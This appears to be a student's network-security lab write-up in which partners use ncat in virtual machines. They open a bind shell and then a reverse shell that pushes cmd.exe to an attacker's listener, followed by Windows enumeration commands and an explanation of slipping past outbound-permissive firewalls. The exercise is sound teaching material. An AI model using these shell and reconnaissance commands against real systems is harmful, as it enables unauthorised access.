# Introduction
In this lab, we learned how to go over attacking each other virtual machines. We do this by using specific commands inside our virtual machines. My partner and I had to switch from Alice and Eve. Eve is the attacker and Alice is the victim.
# Objective 
The objective is to examine and test how threat actors obtain a shell on a remote computer.

#Preparation 
In the lab, each person must change the Network Adapter on their Windows 10 Virtual Machine to NETSEC-Wan.
 
![image](https://user-images.githubusercontent.com/113706426/194169585-a2e6b005-3f07-4c01-9845-a7edf31c575b.png)

* NOTE| We may have to run: `ipconfig/release` ; `ipconfig/renew`

The IP address should look like this in the 10.0.16.XXX range

![ppshell](https://user-images.githubusercontent.com/113706426/194170031-0235af87-614e-43a4-bae4-926760167ca6.png) 

after doing all of this we have to download a map on our Windows 10 Virtual Machine. This is going to help us run all of our commands inside of our Virtual Machine. 

# Scenario and Lab Preparation  
We have to assume two systems can directly communicate with each other on an arbitrary port (ie. there's no firewall or other device preventing them from communicating directly with each other.)  Alice is the victim and Eve is the attacker so one of you will be Alice for the duration of the assignment and the other one Eve.  When the first person is done with this lab, switch roles. 

In this lab, we have to take note of each other's IP addresses. 

We then have to ensure each other that we can ping each other and disable the firewall on both host. we ping each other by using `ping 10.0.16.XXX` (XXX is whatever number is at the end of your IP Address). 

![image](https://user-images.githubusercontent.com/113706426/194171206-bb875ca9-3f11-4533-a549-559c26554c49.png)

# Alice Commands

Alice (Type the command):  `ncat -l 8001 -e cmd.exe -v`

Eve will then connects to Alice's computer on port 8001.

# Eve Commands
Eve (Type the command): `ncat X.X.X.X 8001`
(In the command replace the Xs with the ending number of Alice's IP address of Alice's Computer.)

Eve should see something like this on her system.

Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

c:\Program Files\Nmap>

Eve is then logged into Alice's system and can type commands as if she was sitting in front of Alice's computer.

Eve will then run the command ipconfig /all 

This should display the IP address of the windows system of your partner. 

# Pop Shell Part II
(This is the 2nd part of the lab). 

# Objective
In the 2nd part of the lab, we learn how attackers can bypass firewalls when there is no direct communication from the attacker’s computer to the victim’s computer. 

# Discussion 
So because the attacker in this scenario has access to the victim's PC, they are able to deactivate the firewall. It serves as a simulation of how an attacker may select and open a port on a target machine.

When someone is tricked into opening a document as part of a phishing effort, the attacker can obtain a shell on their machine. Even CAN NOT connect to Alice directly since the victim is protected by a corporate firewall. Instead, a document that links back to Eve's computer is tricked into being opened by Alice.

# Scenario 
Alice is going to be behind a firewall so Eve cannot connect directly to her computer.

# Preparation 

Alice is supposed to have her Network Adapter changed back to LAN segment. 

![image](https://user-images.githubusercontent.com/113706426/194172776-d243b5e8-2666-489e-afea-ee005ba29841.png)

Alice should have the Windows firewall now enabled.  

![image](https://user-images.githubusercontent.com/113706426/194172900-9176edaa-7bc0-467a-91f9-443c930af816.png) 

Eve keeps the Windows firewall Network Adapter on the NETSEC-WAN segment. 

![image](https://user-images.githubusercontent.com/113706426/194173058-71545438-dbe6-4959-97d4-713e3f330c03.png)

# Starting The Lab

Eve then starts her listener: 

Eve will then run the command:  `ncat -l 8080 -vv`

Alice connects to Eve and gives her computer’s command prompt to Eve.  The -e means execute.  In this case, when Alice connects to Eve, Alice will execute the command cmd.exe and push the (command prompt aka shell) over to Eve.

Alice will then use the command: `ncat -vv X.X.X.X 8080 -e cmd.exe`


Eve will then see something like this on her screen: Microsoft Windows [Version 6.1.7601]
Copyright (c) 2009 Microsoft Corporation.  All rights reserved.

c:\Program Files\Nmap>

You can even check this by typing: `ipconfig` 

This should print out the IP addresses on Alice's computer. 

 Here are some other commands used to enumerate a remote computer. 

 Get the list of local users
`net users`

 Enumerate other hosts
`net view`

 Enumerate users on the domain
net users /DOMAIN

List running processes
`tasklist`

 List of services
`tasklist /svc`

 hosts communicated with
 allows enumeration of the internal systems without
 special tools like nmap
`arp -a`

 After getting arp -a and the IP Addresses
 See if you can run remote commands as the user
 Replace IP_ADDRESS with a real IP address from the
 command above.
`tasklist /s IP_ADDRESS`

 Get installed software versions
 WMIC commands may take a few seconds to show output
`wmic product get name, version, installlocation`

 Running process details
`wmic process`

 OS Details
`wmic os`

 User account details
`wmic useraccount`

Detailed host information
`systeminfo`

* (NOTE)All the commands you are running are part of the process of enumeration.  If an attacker can run these types of arbitrary commands, they are beginning the process of scoping out your organization. 

# BE SURE YOU UNDERSTAND HOW THIS WORKS.
This evades most firewalls because most firewalls are configured to allow any outbound traffic.  Since Eve controls the computer on her end, she can allow Alice to connect to any port on her computer.  Even if Alice is behind a restrictive firewall that allows port 80 outbound, Eve can allow her to connect to her computer on Port 80 using the same commands above, except 8080 will become 80.

This is similar to how Malware works.  It executes a command and connects back to the attacker's computer system.  Just as in the command above, the malware can push the victim's shell back to the attacker.









 






 

















